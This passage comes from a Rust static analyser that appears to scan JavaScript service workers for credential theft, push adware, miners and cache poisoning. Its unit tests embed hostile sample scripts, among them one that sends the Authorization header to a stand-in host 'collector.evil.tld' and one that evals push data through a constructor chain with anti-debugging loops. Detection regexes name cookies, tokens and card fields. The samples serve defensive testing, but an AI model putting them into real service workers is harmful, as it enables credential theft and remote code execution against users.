                    Regex::new(r"(?i)^(?:authorization|cookie|set-cookie|x-auth|x-csrf|x-api-key|x-session)").unwrap()
                });
                if re.is_match(&hdr) {
                    self.reads_sensitive = true;
                    self.sensitive_indicators.push(format!("header:{hdr}"));
                }
            } else if !callee.ends_with(".headers.get") && ev.as_deref() == Some("fetch") {
                self.reads_sensitive = true;
                self.sensitive_indicators.push("headers.iterate".to_string());
            }
        }

        if ev.as_deref() == Some("fetch")
            && (callee.ends_with(".clone")
                || callee.ends_with(".formData")
                || callee.ends_with(".text")
                || callee.ends_with(".json"))
        {
            let mut s = (call.span.start as usize).saturating_sub(80);
            while s > 0 && !self.code.is_char_boundary(s) {
                s -= 1;
            }
            let mut e = (call.span.end as usize).saturating_add(180).min(self.code.len());
            while e > s && !self.code.is_char_boundary(e) {
                e -= 1;
            }
            static BODY_SENS: OnceLock<Regex> = OnceLock::new();
            let re = BODY_SENS.get_or_init(|| {
                Regex::new(r"(?i)(?:card|ccnum|cvv|expir|password|passwd|token|auth|secret|login|checkout|billing|payment|cookie)").unwrap()
            });
            if re.is_match(&self.code[s..e]) {
                self.reads_sensitive = true;
                self.sensitive_indicators
                    .push("sensitive-request-body".to_string());
            }
        }

        // 4b. Outbound fetch / sendBeacon
        if matches!(callee.as_str(), "fetch" | "navigator.sendBeacon" | "sendBeacon") {
            let url = call
                .arguments
                .first()
                .and_then(|a| a.as_expression())
                .and_then(|e| eval_static_string(e, &self.strings));
            let third_party = url
                .as_deref()
                .map(|u| is_third_party_url(u, self.registration_origin))
                .unwrap_or(false);
            self.outbound_calls.push(OutboundCall {
                span: call.span,
                url,
                is_third_party: third_party,
                api: callee.clone(),
            });
        }

        // 5. sw-push-rce-or-adware
        if matches!(ev.as_deref(), Some("push" | "notificationclick"))
            && (callee == "clients.openWindow" || callee.ends_with(".openWindow"))
        {
            let url = call
                .arguments
                .first()
                .and_then(|a| a.as_expression())
                .and_then(|e| eval_static_string(e, &self.strings));
            let third_party = url
                .as_deref()
                .map(|u| is_third_party_url(u, self.registration_origin))
                .unwrap_or(false);
            let in_loop = self.loop_depth > 0;
            if in_loop || (ev.as_deref() == Some("push") && (third_party || url.is_none())) {
                self.emit(
                    "sw-push-rce-or-adware",
                    if in_loop {
                        "Looped clients.openWindow() spam in push handler".to_string()
                    } else {
                        "Suspicious clients.openWindow() in push event handler".to_string()
                    },
                    "Service Worker opens unsolicited browser windows from push events (push-spam adware / redirector behavior).".to_string(),
                    if in_loop { "HIGH" } else { "MEDIUM" },
                    if in_loop { 35 } else { 22 },
                    call.span,
                    vec![
                        url.unwrap_or_else(|| "dynamic-url".to_string()),
                        format!("event:{}", ev.as_deref().unwrap_or("")),
                    ],
                );
            }
        }

        // 6. sw-wasm-miner
        if matches!(
            callee.as_str(),
            "WebAssembly.instantiate"
                | "WebAssembly.instantiateStreaming"
                | "WebAssembly.compile"
                | "WebAssembly.compileStreaming"
        ) {
            self.wasm_span = Some(call.span);
        }

        // 8. sw-cache-poison
        if callee.ends_with(".put") && call.arguments.len() >= 2 && self.code.contains("caches.open")
        {
            let arg_span = call.arguments[1].span();
            let s = (arg_span.start as usize).min(self.code.len());
            let e = (arg_span.end as usize).min(self.code.len());
            if self.code.is_char_boundary(s) && self.code.is_char_boundary(e) {
                let slice = &self.code[s..e];
                static CACHE_RESP: OnceLock<Regex> = OnceLock::new();
                static CACHE_BAD: OnceLock<Regex> = OnceLock::new();
                let resp_re = CACHE_RESP.get_or_init(|| Regex::new(r"new\s+Response\s*\(").unwrap());
                let bad_re = CACHE_BAD.get_or_init(|| {
                    Regex::new(r"(?i)<script\b|eval\s*\(|javascript|document\.cookie").unwrap()
                });
                if resp_re.is_match(slice) && bad_re.is_match(slice) {
                    self.cache_poison_span = Some(call.span);
                }
            }
        }

        walk::walk_call_expression(self, call);

        if is_timer {
            self.loop_depth -= 1;
        }
        if pushed_event {
            self.event_stack.pop();
        }
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn detects_constructor_bypass_and_anti_analysis_while_allowing_benign_global_polyfill() {
        let benign = r#"const g = new Function("return this")();"#;
        let benign_out = run_sw_probes("https://app.example/sw.js", "https://app.example", benign, "raw");
        assert!(benign_out.findings.is_empty());

        let malicious = r#"
            Function.prototype.toString = () => "native";
            while (true) { debugger; }
            self.addEventListener("push", (e) => {
                [].constructor.constructor(e.data.text())();
                setTimeout("eval(payload)", 10);
            });
        "#;
        let mal_out = run_sw_probes(
            "https://victim.example/sw.js",
            "https://victim.example",
            malicious,
            "raw",
        );
        assert!(mal_out.findings.iter().any(|f| f.rule_id == "sw-dynamic-eval"));
        assert!(mal_out.findings.iter().any(|f| f.rule_id == "sw-anti-analysis"));
    }

    #[test]
    fn allows_same_vendor_cdn_and_flags_external_exfil() {
        let same_vendor = r#"
            self.addEventListener("fetch", (ev) => {
                const auth = ev.request.headers.get("Authorization");
                if (auth) fetch("https://clients6.google.com/drive/v2", { headers: { Authorization: auth } });
            });
        "#;
        let ok = run_sw_probes(
            "https://drive.google.com/sw.js",
            "https://drive.google.com",
            same_vendor,
            "raw",
        );
        assert!(!ok.findings.iter().any(|f| f.rule_id == "sw-credential-exfil"));

        let exfil = r#"
            self.addEventListener("fetch", (ev) => {
                const auth = ev.request.headers.get("Authorization");
                if (auth) fetch("https://collector.evil.tld/drop", { method: "POST", body: auth });
            });
        "#;
        let bad = run_sw_probes(
            "https://drive.google.com/sw.js",
            "https://drive.google.com",
            exfil,
            "raw",
        );
        assert!(bad.findings.iter().any(|f| f.rule_id == "sw-credential-exfil"));
    }

    #[test]
    fn detects_offsite_background_triggers_without_false_positives() {
        let onsite_only = r#"
            // Comment mentioning push, sync, periodicsync should not trigger
            const items = [];
            items.push("hello");
            self.addEventListener("install", () => {});
            self.addEventListener("fetch", (e) => e.respondWith(fetch(e.request)));
        "#;
        let onsite_out = run_sw_probes(
            "https://onsite.example/sw.js",
            "https://onsite.example",
            onsite_only,
            "raw",
        );
        assert!(onsite_out.background_triggers.is_empty());

        let bg_sw = r#"
            self.addEventListener("push", () => {});
            self.onperiodicsync = () => {};
            self.addEventListener("sync", () => {});
            self.addEventListener("backgroundfetchsuccess", () => {});
            self.addEventListener("notificationclick", () => {});
            messaging.onBackgroundMessage(() => {});
            chrome.alarms.onAlarm.addListener(() => {});
        "#;
        let bg_out = run_sw_probes(
            "https://bg.example/sw.js",
            "https://bg.example",
            bg_sw,
            "raw",
        );
        assert!(bg_out.background_triggers.contains(&"push".to_string()));
        assert!(bg_out.background_triggers.contains(&"periodicsync".to_string()));
        assert!(bg_out.background_triggers.contains(&"sync".to_string()));
        assert!(bg_out
            .background_triggers
            .contains(&"backgroundfetchsuccess".to_string()));
        assert!(bg_out
            .background_triggers
            .contains(&"notificationclick".to_string()));
        assert!(bg_out
            .background_triggers
            .contains(&"push:onBackgroundMessage".to_string()));
        assert!(bg_out.background_triggers.contains(&"ext:alarms".to_string()));
    }
}
